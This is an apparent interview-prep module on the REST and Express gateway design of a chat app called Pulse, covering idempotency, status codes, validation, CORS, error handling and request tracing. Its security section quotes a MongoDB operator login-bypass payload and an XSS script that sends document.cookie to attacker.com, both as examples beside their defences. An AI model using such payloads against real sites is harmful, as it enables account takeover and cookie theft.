# Module 02 — REST API & Express Gateway Architecture

> **Covered Question Section**: 2 (REST API / Express Gateway)

---

## 🌐 Section 2: REST API & Express Architecture

### Q2.1: Why REST for Pulse's API Gateway instead of GraphQL or gRPC?
**Answer**:
Pulse uses REST for its HTTP Gateway while leveraging WebSockets for real-time streaming and WebRTC for media.

#### Why REST over GraphQL?
1. **Caching & HTTP Semantics**: REST leverages standard HTTP caching (ETag, `Cache-Control`) and CDN edge caching natively. GraphQL operates via single `POST /graphql` endpoints, bypassing standard web caching mechanisms.
2. **Predictable Performance**: GraphQL permits clients to execute arbitrary nested queries (e.g. `user { conversations { messages { author { conversations ... } } } }`), introducing resource exhaustion and N+1 query vulnerability unless guarded by complex query-complexity analyzers.
3. **Payload Simplicity**: For well-defined entity CRUD (Users, Channels, Workspaces), REST provides minimal payload parsing overhead.

#### Why REST over gRPC for Client-to-Backend?
gRPC requires HTTP/2 end-to-end and Protobuf serialization. Browser support for native gRPC requires gRPC-Web proxies (e.g. Envoy), adding deployment friction. REST with JSON is natively supported by standard web engines.

---

### Q2.2: Explain HTTP Verbs, Idempotency, and Status Codes used in Pulse.

#### Idempotency Matrix
An operation is **idempotent** if making multiple identical requests has the same effect on server state as a single request.

| Verb | Idempotent? | Safe? | Usage in Pulse |
| :--- | :---: | :---: | :--- |
| `GET` | ✅ Yes | ✅ Yes | Fetch message history, user profile, workspace channels. |
| `POST` | ❌ No | ❌ No | User registration, creating a channel, sending a message via HTTP fallback. |
| `PUT` | ✅ Yes | ❌ No | Complete replacement of integration configuration or user profile. |
| `PATCH` | ❌ No (usually) | ❌ No | Partial update (e.g. updating channel topic or marking message as read). |
| `DELETE` | ✅ Yes | ❌ No | Deleting a message (`DELETE /api/v1/messages/:id`), revoking integration. |

#### HTTP Status Codes in Pulse
- `200 OK`: Successful synchronous fetch/update.
- `201 Created`: Resource successfully created (returns `Location` header and created entity).
- `202 Accepted`: Asynchronous task enqueued (e.g. Webhook received and enqueued to BullMQ).
- `400 Bad Request`: Validation failure (missing required fields, malformed JSON).
- `401 Unauthorized`: Authentication missing or token expired/invalid.
- `403 Forbidden`: Authenticated user lacks permission for target resource (RBAC/ABAC check failure).
- `404 Not Found`: Resource ID does not exist.
- `409 Conflict`: Resource state conflict (e.g. email or username already registered).
- `422 Unprocessable Entity`: Syntactically correct JSON body containing semantic validation errors.
- `429 Too Many Requests`: Rate limit exceeded.
- `500 Internal Server Error`: Unhandled server exception.
- `502 Bad Gateway / 503 Service Unavailable`: Upstream service (MongoDB / Redis) unreachable.

---

### Q2.3: How do you validate request bodies and sanitize input?
**Answer**:
Input validation occurs strictly before request execution using **Joi** / **express-validator** schemas and middleware.

```javascript
// Middleware: server/src/validators/auth.validator.js
const { body, validationResult } = require('express-validator');

const registerValidationRules = () => [
  body('email').isEmail().normalizeEmail().withMessage('Invalid email format'),
  body('password')
    .isLength({ min: 12 })
    .matches(/^(?=.*[a-z])(?=.*[A-Z])(?=.*\d)(?=.*[@$!%*?&])/)
    .withMessage('Password must contain uppercase, lowercase, number, and special character'),
];

const validate = (req, res, next) => {
  const errors = validationResult(req);
  if (errors.isEmpty()) return next();
  return res.status(422).json({ errors: errors.array() });
};
```

---

### Q2.4: How do you protect against NoSQL Injection, XSS, CSRF, and CORS issues?

#### 1. NoSQL Injection Prevention
Attackers inject MongoDB operators (e.g. `{ "username": { "$ne": null }, "password": { "$ne": null } }`) to bypass login checks.
- **Defense**: `express-mongo-sanitize` middleware strips any keys starting with `$` or containing `.`.

#### 2. Cross-Site Scripting (XSS) Prevention
Attackers inject `<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>` into chat messages.
- **Defense**:
  - `xss-clean` middleware strips HTML tags from input fields.
  - React automatically escapes rendered strings in JSX.
  - HTTP-Only, `SameSite=Strict` flags on cookies prevent JavaScript from accessing refresh tokens.

#### 3. Cross-Site Request Forgery (CSRF) Prevention
Attackers trick a user's browser into executing unauthorized requests against Pulse while authenticated.
- **Defense**: Access tokens are transmitted via `Authorization: Bearer <JWT>` headers rather than implicit ambient browser cookies. For cookie-based endpoints, CSRF Anti-Forgery Tokens (Double Submit Cookie pattern) are enforced.

#### 4. CORS Configuration
```javascript
// server/src/config/cors.config.js
const corsOptions = {
  origin: (origin, callback) => {
    const allowedOrigins = process.env.ALLOWED_ORIGINS.split(',');
    if (!origin || allowedOrigins.includes(origin)) {
      callback(null, true);
    } else {
      callback(new Error('CORS policy violation'));
    }
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization', 'X-Request-ID']
};
```
*Note: CORS is a browser security enforcement mechanism, NOT server authentication. Server endpoints must independently enforce token authorization.*

---

### Q2.5: How do you structure Controllers vs Services vs Models?
Pulse strictly adheres to the **Layered Architecture Pattern**:

```
┌────────────────────────────────────────────────────────┐
│ HTTP Request                                           │
└───────────────────────────┬────────────────────────────┘
                            ▼
┌────────────────────────────────────────────────────────┐
│ Controllers (HTTP Adapter)                             │
│ - Parses HTTP params, query, body                      │
│ - Calls Service layer                                  │
│ - Returns HTTP status & JSON                           │
└───────────────────────────┬────────────────────────────┘
                            ▼
┌────────────────────────────────────────────────────────┐
│ Services (Business Logic)                              │
│ - Pure business rules & domain invariants              │
│ - Orchestrates database queries, queues, external APIs │
│ - Throws custom Application Errors                     │
└───────────────────────────┬────────────────────────────┘
                            ▼
┌────────────────────────────────────────────────────────┐
│ Data Access Layer / Models (Mongoose Schemas)          │
│ - Defines DB structure, indexes, static helpers        │
└────────────────────────────────────────────────────────┘
```

---

### Q2.6: How do you handle errors globally in Express?
**Answer**:
Express catches synchronous and asynchronous errors via a centralized Error Handling Middleware.

```javascript
// server/src/middleware/errorHandler.middleware.js
class AppError extends Error {
  constructor(message, statusCode) {
    super(message);
    this.statusCode = statusCode;
    this.status = `${statusCode}`.startsWith('4') ? 'fail' : 'error';
    this.isOperational = true;
  }
}

const globalErrorHandler = (err, req, res, next) => {
  err.statusCode = err.statusCode || 500;
  err.status = err.status || 'error';

  const requestId = req.requestId || 'N/A';

  // Log full error stack internally
  logger.error(`[ReqID: ${requestId}] ${err.statusCode} - ${err.message}`, { stack: err.stack });

  if (process.env.NODE_ENV === 'development') {
    return res.status(err.statusCode).json({
      status: err.status,
      error: err,
      message: err.message,
      stack: err.stack
    });
  }

  // Production response (do NOT leak stack traces)
  if (err.isOperational) {
    return res.status(err.statusCode).json({
      status: err.status,
      message: err.message,
      requestId
    });
  }

  // Programming/unknown errors: leak generic message
  return res.status(500).json({
    status: 'error',
    message: 'Something went wrong on our end',
    requestId
  });
};
```

---

### Q2.7: How do you trace a request across async operations using `x-request-id` and `AsyncLocalStorage`?
**Answer**:
Node.js lacks traditional thread-local storage. When multiple requests execute concurrently over the single-threaded event loop, logging context (e.g. `userId` or `requestId`) can become mixed up across async callbacks.

Pulse utilizes Node's built-in `AsyncLocalStorage` API to maintain request-scoped context across async operations:

```javascript
// server/src/utils/context.js
const { AsyncLocalStorage } = require('async_hooks');
const asyncLocalStorage = new AsyncLocalStorage();

const requestContextMiddleware = (req, res, next) => {
  const requestId = req.headers['x-request-id'] || crypto.randomUUID();
  res.setHeader('X-Request-ID', requestId);
  
  const store = new Map();
  store.set('requestId', requestId);
  store.set('userId', req.user?.id);

  asyncLocalStorage.run(store, () => {
    next();
  });
};

const getRequestId = () => asyncLocalStorage.getStore()?.get('requestId');

module.exports = { requestContextMiddleware, getRequestId };
```

Every logger invocation reads `getRequestId()`, automatically appending `[x-request-id: uuid]` to all system log lines without manually passing `requestId` down through every service function.

---

### Q2.8: How do you prevent long-running requests from exhausting Node workers?
1. **Express Timeout Middleware**: Hard limit requests using `connect-timeout` (e.g. 10s max execution time per HTTP request).
2. **Offload Heavy Compute**: Offload CPU-bound tasks (image resize, document parsing, AI embeddings) to BullMQ queues.
3. **Aborting Upstream HTTP Calls**: Use `AbortController` signals linked to request cancellation so upstream queries terminate if the client disconnects prematurely.
